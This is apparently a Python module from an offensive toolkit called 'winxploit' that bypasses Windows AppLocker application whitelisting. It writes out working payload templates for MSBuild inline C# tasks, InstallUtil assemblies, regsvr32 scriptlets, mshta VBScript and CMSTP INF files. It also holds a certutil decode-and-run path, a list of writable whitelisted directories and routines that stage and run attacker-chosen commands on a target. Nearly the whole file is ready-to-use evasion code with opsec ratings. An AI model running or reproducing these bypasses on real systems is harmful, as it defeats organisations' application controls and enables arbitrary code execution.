"""
winxploit.modules.evasion.applocker - AppLocker Bypass Module
===============================================================

Bypasses Windows AppLocker application whitelisting restrictions
using trusted Windows binaries (LOLBins), writable whitelisted
directories, and alternative code execution mechanisms.

Techniques implemented:

1. **Find Writable Directories** -- Scans for directories that are
   both writable by the current user and allowed by AppLocker policy
   (e.g., ``C:\\Windows\\Temp``, ``C:\\Windows\\Tasks``,
   ``C:\\ProgramData\\`` subpaths).

2. **MSBuild Execution** -- Uses ``MSBuild.exe`` to execute inline
   C# tasks from a crafted ``.csproj`` file, bypassing script
   execution restrictions.

3. **InstallUtil Execution** -- Leverages ``InstallUtil.exe`` to
   load and execute a .NET assembly containing arbitrary code in
   the ``[RunInstaller]`` attributed class.

4. **RegSvr32 Execution** -- Uses ``regsvr32.exe`` to download
   and execute a scriptlet (.sct) file via COM scriptlets.

5. **MSHTA Execution** -- Uses ``mshta.exe`` to execute HTA
   applications or inline VBScript/JScript.

6. **CMSTP Execution** -- Abuses ``cmstp.exe`` (Connection Manager
   Service Profile Installer) to execute arbitrary commands via
   a crafted INF file.

7. **CertUtil Execution** -- Uses ``certutil.exe`` to decode
   Base64-encoded payloads, effectively acting as a file
   transfer and decode mechanism.

8. **Auto** -- Automatically selects the best available technique.

MITRE ATT&CK: T1218 (System Binary Proxy Execution)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# Payload factory integration: factory-generated HTA and SCT templates can
# be used as alternatives to the hardcoded templates in this module.  The
# factory templates are centrally maintained in the payload engine.
from winxploit.payload.templates.script_templates import (
    generate_hta_payload,
    generate_sct_payload,
)

# ---------------------------------------------------------------------------
# Template payloads
# ---------------------------------------------------------------------------

# MSBuild inline task template
_MSBUILD_TEMPLATE = textwrap.dedent(r"""
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="WxExec">
    <WxTask />
  </Target>
  <UsingTask TaskName="WxTask" TaskFactory="CodeTaskFactory"
    AssemblyFile="Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Code Type="Class" Language="cs">
        <![CDATA[
        using System;
        using System.Diagnostics;
        using Microsoft.Build.Framework;
        using Microsoft.Build.Utilities;
        public class WxTask : Task {{
            public override bool Execute() {{
                Process.Start(new ProcessStartInfo {{
                    FileName = "cmd.exe",
                    Arguments = "/c {COMMAND}",
                    UseShellExecute = false,
                    CreateNoWindow = true
                }});
                return true;
            }}
        }}
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
""").strip()

# InstallUtil C# assembly template
_INSTALLUTIL_TEMPLATE = textwrap.dedent(r"""
using System;
using System.Diagnostics;
using System.ComponentModel;
using System.Configuration.Install;
[RunInstaller(true)]
public class WxInstall : Installer {{
    public override void Uninstall(System.Collections.IDictionary savedState) {{
        Process.Start(new ProcessStartInfo {{
            FileName = "cmd.exe",
            Arguments = "/c {COMMAND}",
            UseShellExecute = false,
            CreateNoWindow = true
        }});
    }}
}}
""").strip()

# RegSvr32 scriptlet template
_REGSVR32_SCT_TEMPLATE = textwrap.dedent(r"""
<?XML version="1.0"?>
<scriptlet>
  <registration progid="WxObj" classid="{{00000000-0000-0000-0000-000000000001}}">
    <script language="JScript">
      <![CDATA[
        var r = new ActiveXObject("WScript.Shell").Run("{COMMAND}", 0, true);
      ]]>
    </script>
  </registration>
</scriptlet>
""").strip()

# MSHTA inline VBScript template
# The VBScript Execute() requires doubled-up double quotes inside the
# outer double-quoted string.  The `close` statement terminates the
# MSHTA window after execution.  The `:` is VBScript statement
# separator (equivalent to newline).
_MSHTA_TEMPLATE = (
    'mshta "vbscript:Execute(""CreateObject(""""Wscript.Shell"""").Run '
    '""""cmd /c {COMMAND}"""", 0, True:close"")"'
)

# CMSTP INF template
_CMSTP_INF_TEMPLATE = textwrap.dedent(r"""
[version]
Signature=$chicago$
AdvancedINF=2.5
[DefaultInstall_SingleUser]
UnRegisterOCXs=UnRegisterOCXSection
[UnRegisterOCXSection]
%11%\scrobj.dll,NI,{SCRIPTLET_URL}
[Strings]
AppAct = "SOFTWARE\Microsoft\Connection Manager"
ServiceName="WxCmstp"
ShortSvcName="WxCmstp"
""").strip()

# Known writable + whitelisted directories
_WRITABLE_DIRS = [
    r"C:\Windows\Temp",
    r"C:\Windows\Tasks",
    r"C:\Windows\tracing",
    r"C:\Windows\Registration\CRMLog",
    r"C:\Windows\System32\FxsTmp",
    r"C:\Windows\System32\com\dmp",
    r"C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys",
    r"C:\Windows\System32\spool\drivers\color",
    r"C:\Windows\System32\spool\PRINTERS",
    r"C:\Windows\System32\spool\SERVERS",
    r"C:\Windows\SysWOW64\FxsTmp",
    r"C:\Windows\SysWOW64\com\dmp",
    r"C:\Windows\SysWOW64\Tasks",
]


class AppLockerBypassModule(BaseModule):
    """Bypass AppLocker application whitelisting using LOLBins.

    Uses trusted Microsoft-signed binaries to execute arbitrary
    code in environments where AppLocker restricts script and
    executable execution.
    """

    # -- Module metadata ----------------------------------------------------

    name = "evasion/applocker"
    description = (
        "Bypass AppLocker application whitelisting restrictions using "
        "LOLBins (MSBuild, InstallUtil, RegSvr32, MSHTA, CMSTP, CertUtil)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1218/",
        "https://lolbas-project.github.io/",
        "https://github.com/api0cradle/UltimateAppLockerByPassList",
    ]
    mitre_attack = ["T1218"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Temporary payload files (csproj, cs, sct, inf)",
        "Process creation events for LOLBins (MSBuild, InstallUtil, etc.)",
        "C# compiler invocation (InstallUtil technique)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Instance state -----------------------------------------------------

    _technique_used: str
    _temp_files: list[str]

    def __init__(self) -> None:
        self._technique_used = ""
        self._temp_files = []
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TECHNIQUE",
            description="AppLocker bypass technique to use",
            option_type=OptionType.ENUM,
            required=True,
            default="auto",
            choices=[
                "find_dirs",
                "msbuild",
                "installutil",
                "regsvr32",
                "mshta",
                "cmstp",
                "certutil",
                "auto",
            ],
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Path to payload file to execute (alternative to PAYLOAD_CODE)",
            option_type=OptionType.STRING,
            required=False,
            default=None,
        )
        self.register_option(
            name="PAYLOAD_CODE",
            description="Command or code to execute via LOLBin",
            option_type=OptionType.STRING,
            required=False,
            default="whoami > C:\\Windows\\Temp\\applocker_bypass.txt",
        )
        self.register_option(
            name="OUTPUT_PATH",
            description="Directory for staging payload files",
            option_type=OptionType.STRING,
            required=False,
            default=r"C:\Windows\Temp",
        )
        self.register_option(
            name="USE_PAYLOAD_FACTORY",
            description=(
                "Use the payload factory's HTA/SCT generators for MSHTA "
                "and RegSvr32 bypass techniques instead of the hardcoded "
                "templates.  The factory templates include enhanced features "
                "like self-closing HTA windows and richer SCT metadata."
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check if AppLocker is active and bypass is needed."""
        try:
            # Check if AppIDSvc service is running
            stdout, _, rc = await self._exec(
                session, "sc query AppIDSvc 2>nul"
            )
            applocker_active = rc == 0 and "RUNNING" in (stdout or "").upper()

            if not applocker_active:
                # Check registry for AppLocker rules
                stdout2, _, rc2 = await self._exec(
                    session,
                    r'reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\SrpV2" 2>nul',
                )
                if rc2 != 0 or not (stdout2 or "").strip():
                    return CheckResult.not_vulnerable(
                        details="AppLocker does not appear to be configured.",
                    )

            # Enumerate AppLocker rules via Get-AppLockerPolicy
            rule_stdout, _, rule_rc = await self._exec(
                session,
                'powershell.exe -NoProfile -NonInteractive -Command "'
                "try { $p = Get-AppLockerPolicy -Effective -ErrorAction Stop; "
                "$p.RuleCollections | ForEach-Object { "
                "Write-Output (($_.RuleCollectionType).ToString() + ':' + $_.Count) } "
                "} catch { Write-Output 'APPLOCKER_ENUM_FAILED' }"
                '"',
            )
            if rule_stdout and "APPLOCKER_ENUM_FAILED" not in rule_stdout:
                output_rules = [
                    line.strip() for line in rule_stdout.splitlines()
                    if line.strip() and ":" in line
                ]
                if output_rules:
                    rules_summary = "; ".join(output_rules)
                else:
                    rules_summary = "no rules found"
            else:
                rules_summary = "could not enumerate"

            # Check which LOLBins are available
            lolbins = await self._check_lolbin_availability(session)
            available = [name for name, path in lolbins.items() if path]

            if available:
                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        f"AppLocker is active (rules: {rules_summary}). "
                        f"Available LOLBins for bypass: {', '.join(available)}"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.5,
                details=(
                    f"AppLocker is active (rules: {rules_summary}) but "
                    "could not confirm LOLBin availability."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"AppLocker check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the selected AppLocker bypass technique."""
        start_time = datetime.now(UTC)
        technique = self.get_option("TECHNIQUE")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  APPLOCKER BYPASS")
        output_lines.append("=" * 70)
        output_lines.append("")

        # Sanitize user-controlled inputs
        for opt_name in ("PAYLOAD_CODE", "OUTPUT_PATH", "PAYLOAD_PATH"):
            opt_val = self.get_option(opt_name)
            if opt_val:
                try:
                    sanitize_command_arg(opt_val)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid {opt_name} option: {exc}",
                        output="\n".join(output_lines),
                    )

        try:
            if technique == "find_dirs":
                success = await self._find_writable_dirs(session, output_lines, artifacts)
            elif technique == "auto":
                success = await self._auto_bypass(session, output_lines, artifacts)
            elif technique == "msbuild":
                success = await self._msbuild_bypass(session, output_lines, artifacts)
            elif technique == "installutil":
                success = await self._installutil_bypass(session, output_lines, artifacts)
            elif technique == "regsvr32":
                success = await self._regsvr32_bypass(session, output_lines, artifacts)
            elif technique == "mshta":
                success = await self._mshta_bypass(session, output_lines, artifacts)
            elif technique == "cmstp":
                success = await self._cmstp_bypass(session, output_lines, artifacts)
            elif technique == "certutil":
                success = await self._certutil_bypass(session, output_lines, artifacts)
            else:
                return ModuleResult.failure(
                    error=f"Unknown technique: {technique}",
                    output="\n".join(output_lines),
                )

            if not success:
                return ModuleResult.failure(
                    error="AppLocker bypass failed",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"AppLocker bypass execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # Clean up temporary files
        output_lines.append("")
        output_lines.append("[*] Cleaning up temporary files ...")
        for temp_file in self._temp_files:
            _, _, rc = await self._exec(session, f'del /f /q "{temp_file}" 2>nul')
            if rc == 0:
                output_lines.append(f"[+] Removed: {temp_file}")

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  APPLOCKER BYPASS COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": self._technique_used,
                "payload": self.get_option("PAYLOAD_CODE"),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1218"],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Technique Implementations
    # ======================================================================

    async def _auto_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Automatically try bypass techniques in order."""
        output_lines.append("[*] Auto mode: checking available LOLBins ...")

        lolbins = await self._check_lolbin_availability(session)
        output_lines.append("[*] LOLBin availability:")
        for name, path in lolbins.items():
            status = f"FOUND ({path})" if path else "NOT FOUND"
            output_lines.append(f"    {name}: {status}")
        output_lines.append("")

        # Try in order of reliability / stealth
        techniques = [
            ("msbuild", self._msbuild_bypass, lolbins.get("MSBuild")),
            ("installutil", self._installutil_bypass, lolbins.get("InstallUtil")),
            ("mshta", self._mshta_bypass, lolbins.get("MSHTA")),
            ("regsvr32", self._regsvr32_bypass, lolbins.get("RegSvr32")),
            ("cmstp", self._cmstp_bypass, lolbins.get("CMSTP")),
        ]

        for name, func, available in techniques:
            if available:
                output_lines.append(f"[*] Trying {name} bypass ...")
                if await func(session, output_lines, artifacts):
                    return True
                output_lines.append(f"[-] {name} bypass failed, trying next ...")
                output_lines.append("")

        output_lines.append("[-] All bypass techniques failed")
        return False

    async def _find_writable_dirs(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Find directories that are both writable and AppLocker-allowed."""
        output_lines.append("[*] Technique: Find Writable + Allowed Directories")
        output_lines.append("[*] Scanning known writable paths within Windows directory ...")

        writable_found: list[str] = []

        for dir_path in _WRITABLE_DIRS:
            # Test if directory exists and is writable
            test_file = f"{dir_path}\\wx_test_{id(self)}.tmp"
            cmd = (
                f'echo test > "{test_file}" 2>nul && '
                f'del "{test_file}" 2>nul && echo WRITABLE'
            )
            stdout, _, rc = await self._exec(session, cmd)

            if "WRITABLE" in (stdout or ""):
                writable_found.append(dir_path)
                output_lines.append(f"[+] Writable: {dir_path}")
            else:
                output_lines.append(f"[-] Not writable: {dir_path}")

        output_lines.append("")
        if writable_found:
            output_lines.append(f"[+] Found {len(writable_found)} writable directory(ies)")
            output_lines.append("[*] These can be used to stage payloads for LOLBin execution")
            self._technique_used = "find_dirs"
            return True
        else:
            output_lines.append("[-] No writable directories found")
            return False

    async def _msbuild_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Execute code via MSBuild.exe inline task.

        Creates a ``.csproj`` file containing an inline C# task that
        executes the payload.  MSBuild is trusted by AppLocker and
        can compile and execute arbitrary C# code.
        """
        output_lines.append("[*] Technique: MSBuild.exe Inline Task Execution")
        command = self.get_option("PAYLOAD_CODE") or "whoami"
        staging_dir = self.get_option("OUTPUT_PATH") or r"C:\Windows\Temp"

        # Find MSBuild
        msbuild_path = await self._find_lolbin(session, "MSBuild.exe")
        if not msbuild_path:
            output_lines.append("[-] MSBuild.exe not found")
            return False

        output_lines.append(f"[*] MSBuild found at: {msbuild_path}")

        # Create the .csproj payload
        csproj_content = _MSBUILD_TEMPLATE.replace(
            "{COMMAND}", command.replace('"', '&quot;')
        )
        csproj_path = f"{staging_dir}\\wx_task.csproj"

        # Write the file
        if not await self._write_file(session, csproj_path, csproj_content):
            output_lines.append("[-] Failed to write .csproj payload")
            return False

        self._temp_files.append(csproj_path)
        output_lines.append(f"[+] Payload written to: {csproj_path}")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=csproj_path,
            action=ArtifactAction.CREATED,
            cleanup_command=f'del /f /q "{csproj_path}"',
            description="MSBuild inline task payload file",
        ))

        # Execute via MSBuild
        output_lines.append("[*] Executing via MSBuild ...")
        stdout, stderr, rc = await self._exec(
            session,
            f'"{msbuild_path}" "{csproj_path}" /nologo /noconsolelogger 2>nul',
        )

        if rc == 0:
            output_lines.append("[+] MSBuild execution completed successfully")
            self._technique_used = "msbuild"
            return True

        output_lines.append(f"[-] MSBuild execution failed: {(stderr or stdout or '').strip()}")
        return False

    async def _installutil_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Execute code via InstallUtil.exe.

        Compiles a C# assembly with a ``[RunInstaller(true)]`` class
        and executes it via ``InstallUtil /U`` (uninstall mode), which
        runs the ``Uninstall()`` method containing the payload.

        NOTE: InstallUtil is deprecated on .NET 6+ (only available in
        .NET Framework 4.x).  On systems with only .NET 6+, this
        technique will not work unless a .NET Framework 4.x install
        is present.
        """
        output_lines.append("[*] Technique: InstallUtil.exe Execution")
        output_lines.append("[!] NOTE: InstallUtil is deprecated on .NET 6+ -- requires .NET Framework 4.x")
        command = self.get_option("PAYLOAD_CODE") or "whoami"
        staging_dir = self.get_option("OUTPUT_PATH") or r"C:\Windows\Temp"

        # Find InstallUtil
        installutil_path = await self._find_lolbin(session, "InstallUtil.exe")
        if not installutil_path:
            output_lines.append("[-] InstallUtil.exe not found (may be .NET 6+ only system)")
            return False

        # Find csc.exe for compilation
        csc_path = await self._find_lolbin(session, "csc.exe")
        if not csc_path:
            output_lines.append("[-] csc.exe not found -- cannot compile assembly")
            return False

        output_lines.append(f"[*] InstallUtil: {installutil_path}")
        output_lines.append(f"[*] C# compiler: {csc_path}")

        # Create the C# source
        cs_content = _INSTALLUTIL_TEMPLATE.replace(
            "{COMMAND}", command.replace('"', '\\"')
        )
        cs_path = f"{staging_dir}\\wx_install.cs"
        dll_path = f"{staging_dir}\\wx_install.dll"

        if not await self._write_file(session, cs_path, cs_content):
            output_lines.append("[-] Failed to write C# source")
            return False

        self._temp_files.append(cs_path)
        self._temp_files.append(dll_path)

        # Compile
        output_lines.append("[*] Compiling C# assembly ...")
        _, stderr, rc = await self._exec(
            session,
            f'"{csc_path}" /target:library /out:"{dll_path}" "{cs_path}" 2>nul',
        )

        if rc != 0:
            output_lines.append(f"[-] Compilation failed: {(stderr or '').strip()}")
            return False

        output_lines.append("[+] Assembly compiled")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=dll_path,
            action=ArtifactAction.CREATED,
            cleanup_command=f'del /f /q "{dll_path}"',
            description="InstallUtil payload assembly",
        ))

        # Execute via InstallUtil /U (runs Uninstall method)
        output_lines.append("[*] Executing via InstallUtil /U ...")
        stdout, stderr, rc = await self._exec(
            session,
            f'"{installutil_path}" /logfile= /LogToConsole=false /U "{dll_path}" 2>nul',
        )

        if rc == 0:
            output_lines.append("[+] InstallUtil execution completed")
            self._technique_used = "installutil"
            return True

        output_lines.append(f"[-] InstallUtil execution failed: {(stderr or '').strip()}")
        return False

    async def _regsvr32_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Execute code via regsvr32.exe using a COM scriptlet."""
        output_lines.append("[*] Technique: RegSvr32.exe Scriptlet Execution")
        command = self.get_option("PAYLOAD_CODE") or "whoami"
        staging_dir = self.get_option("OUTPUT_PATH") or r"C:\Windows\Temp"
        use_factory = self.get_option("USE_PAYLOAD_FACTORY")

        # Create the .sct scriptlet -- use payload factory if requested,
        # otherwise fall back to the hardcoded template.
        if use_factory:
            output_lines.append(
                "[*] Using payload factory generate_sct_payload()"
            )
            sct_content = generate_sct_payload(command)
        else:
            sct_content = _REGSVR32_SCT_TEMPLATE.replace(
                "{COMMAND}", command.replace('"', '""')
            )
        sct_path = f"{staging_dir}\\wx_payload.sct"

        if not await self._write_file(session, sct_path, sct_content):
            output_lines.append("[-] Failed to write scriptlet")
            return False

        self._temp_files.append(sct_path)
        output_lines.append(f"[+] Scriptlet written to: {sct_path}")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=sct_path,
            action=ArtifactAction.CREATED,
            cleanup_command=f'del /f /q "{sct_path}"',
            description="RegSvr32 COM scriptlet payload",
        ))

        # Execute
        output_lines.append("[*] Executing via regsvr32.exe /s /n /u /i ...")
        _, stderr, rc = await self._exec(
            session,
            f'regsvr32.exe /s /n /u /i:"{sct_path}" scrobj.dll',
        )

        # regsvr32 may return non-zero but still execute the payload
        output_lines.append("[+] RegSvr32 scriptlet execution attempted")
        self._technique_used = "regsvr32"
        return True

    async def _mshta_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Execute code via mshta.exe using inline VBScript."""
        output_lines.append("[*] Technique: MSHTA.exe Inline VBScript Execution")
        command = self.get_option("PAYLOAD_CODE") or "whoami"
        use_factory = self.get_option("USE_PAYLOAD_FACTORY")

        # Check if mshta.exe is available
        mshta_path = await self._find_lolbin(session, "mshta.exe")
        if not mshta_path:
            output_lines.append("[-] mshta.exe not found")
            return False

        output_lines.append(f"[*] MSHTA found at: {mshta_path}")

        # When using the payload factory, generate a full HTA file and
        # execute it instead of the inline VBScript approach.  The factory
        # HTA includes self-closing window logic.
        if use_factory:
            output_lines.append(
                "[*] Using payload factory generate_hta_payload()"
            )
            staging_dir = self.get_option("OUTPUT_PATH") or r"C:\Windows\Temp"
            hta_content = generate_hta_payload(command)
            hta_path = f"{staging_dir}\\wx_mshta.hta"

            if not await self._write_file(session, hta_path, hta_content):
                output_lines.append(
                    "[-] Failed to write HTA file; falling back to "
                    "inline VBScript"
                )
            else:
                self._temp_files.append(hta_path)
                artifacts.append(Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=hta_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{hta_path}"',
                    description="Factory-generated HTA payload for MSHTA bypass",
                ))
                output_lines.append(f"[+] HTA payload written to: {hta_path}")
                output_lines.append("[*] Executing via MSHTA HTA file ...")
                _, stderr, rc = await self._exec(
                    session, f'"{mshta_path}" "{hta_path}"'
                )
                await self._exec(session, "ping -n 3 127.0.0.1 >nul")
                output_lines.append("[+] MSHTA HTA execution completed")
                self._technique_used = "mshta"
                return True

        # Fallback / default: Build inline VBScript command
        mshta_cmd = _MSHTA_TEMPLATE.replace("{COMMAND}", command)
        output_lines.append("[*] Executing via MSHTA inline VBScript ...")

        _, stderr, rc = await self._exec(session, mshta_cmd)

        # Wait for execution
        await self._exec(session, "ping -n 3 127.0.0.1 >nul")

        output_lines.append("[+] MSHTA execution completed")
        self._technique_used = "mshta"
        return True

    async def _cmstp_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Execute code via cmstp.exe using a crafted INF file."""
        output_lines.append("[*] Technique: CMSTP.exe INF Execution")
        command = self.get_option("PAYLOAD_CODE") or "whoami"
        staging_dir = self.get_option("OUTPUT_PATH") or r"C:\Windows\Temp"

        # Create the .sct scriptlet for CMSTP
        sct_content = _REGSVR32_SCT_TEMPLATE.replace(
            "{COMMAND}", command.replace('"', '""')
        )
        sct_path = f"{staging_dir}\\wx_cmstp.sct"

        if not await self._write_file(session, sct_path, sct_content):
            output_lines.append("[-] Failed to write scriptlet")
            return False

        self._temp_files.append(sct_path)

        # Create the INF file
        inf_content = _CMSTP_INF_TEMPLATE.replace("{SCRIPTLET_URL}", sct_path)
        inf_path = f"{staging_dir}\\wx_cmstp.inf"

        if not await self._write_file(session, inf_path, inf_content):
            output_lines.append("[-] Failed to write INF file")
            return False

        self._temp_files.append(inf_path)
        output_lines.append(f"[+] INF file written to: {inf_path}")
        artifacts.append(Artifact(
            artifact_type=ArtifactType.FILE,
            path=inf_path,
            action=ArtifactAction.CREATED,
            cleanup_command=f'del /f /q "{inf_path}"',
            description="CMSTP INF bypass payload",
        ))

        # Execute via cmstp /s
        output_lines.append("[*] Executing via cmstp.exe /s ...")
        _, stderr, rc = await self._exec(
            session,
            f'cmstp.exe /s "{inf_path}" 2>nul',
        )

        output_lines.append("[+] CMSTP execution attempted")
        self._technique_used = "cmstp"
        return True

    async def _certutil_bypass(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Use certutil.exe to decode and execute a Base64 payload."""
        output_lines.append("[*] Technique: CertUtil.exe Base64 Decode")
        staging_dir = self.get_option("OUTPUT_PATH") or r"C:\Windows\Temp"
        payload_path = self.get_option("PAYLOAD_PATH")

        if not payload_path:
            output_lines.append(
                "[-] PAYLOAD_PATH required for certutil technique "
                "(path to Base64-encoded file to decode)"
            )
            return False

        output_lines.append(f"[*] Decoding payload: {payload_path}")
        output_path = f"{staging_dir}\\wx_decoded.exe"

        _, stderr, rc = await self._exec(
            session,
            f'certutil.exe -decode "{payload_path}" "{output_path}" 2>nul',
        )

        if rc == 0:
            output_lines.append(f"[+] Payload decoded to: {output_path}")
            self._temp_files.append(output_path)
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=output_path,
                action=ArtifactAction.CREATED,
                cleanup_command=f'del /f /q "{output_path}"',
                description="CertUtil decoded payload",
            ))

            # Execute the decoded payload
            output_lines.append("[*] Executing decoded payload ...")
            _, _, rc2 = await self._exec(
                session, f'"{output_path}" 2>nul'
            )
            output_lines.append("[+] CertUtil decode + execute completed")
            self._technique_used = "certutil"
            return True

        output_lines.append(f"[-] CertUtil decode failed: {(stderr or '').strip()}")
        return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _check_lolbin_availability(
        self, session: Any
    ) -> dict[str, str | None]:
        """Check which LOLBins are available on the target."""
        lolbins = {
            "MSBuild": None,
            "InstallUtil": None,
            "RegSvr32": None,
            "MSHTA": None,
            "CMSTP": None,
            "CertUtil": None,
        }

        for name, exe_name in [
            ("MSBuild", "MSBuild.exe"),
            ("InstallUtil", "InstallUtil.exe"),
            ("RegSvr32", "regsvr32.exe"),
            ("MSHTA", "mshta.exe"),
            ("CMSTP", "cmstp.exe"),
            ("CertUtil", "certutil.exe"),
        ]:
            path = await self._find_lolbin(session, exe_name)
            if path:
                lolbins[name] = path

        return lolbins

    async def _find_lolbin(self, session: Any, exe_name: str) -> str | None:
        """Find a LOLBin executable on the system."""
        # Check .NET Framework directories for MSBuild/InstallUtil/csc
        if exe_name.lower() in ("msbuild.exe", "installutil.exe", "csc.exe"):
            fw_cmd = (
                f'dir /s /b "C:\\Windows\\Microsoft.NET\\Framework64\\{exe_name}" 2>nul'
            )
            stdout, _, rc = await self._exec(session, fw_cmd)
            if rc == 0 and (stdout or "").strip():
                # Return the latest version found
                paths = [p.strip() for p in stdout.strip().splitlines() if p.strip()]
                if paths:
                    return paths[-1]

            # Try 32-bit framework
            fw_cmd32 = (
                f'dir /s /b "C:\\Windows\\Microsoft.NET\\Framework\\{exe_name}" 2>nul'
            )
            stdout2, _, rc2 = await self._exec(session, fw_cmd32)
            if rc2 == 0 and (stdout2 or "").strip():
                paths = [p.strip() for p in stdout2.strip().splitlines() if p.strip()]
                if paths:
                    return paths[-1]

        # Check System32
        stdout, _, rc = await self._exec(
            session,
            f'where {exe_name} 2>nul',
        )
        if rc == 0 and (stdout or "").strip():
            return stdout.strip().splitlines()[0].strip()

        return None

    async def _write_file(
        self, session: Any, path: str, content: str
    ) -> bool:
        """Write content to a file on the target."""
        escaped_content = content.replace("'", "''")
        cmd = (
            f'powershell.exe -NoProfile -NonInteractive -Command "'
            f"Set-Content -Path '{path}' -Value '{escaped_content}' -Force; "
            f"if (Test-Path '{path}') {{ Write-Output 'WRITE_SUCCESS' }}"
            f'"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        return "WRITE_SUCCESS" in (stdout or "")

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
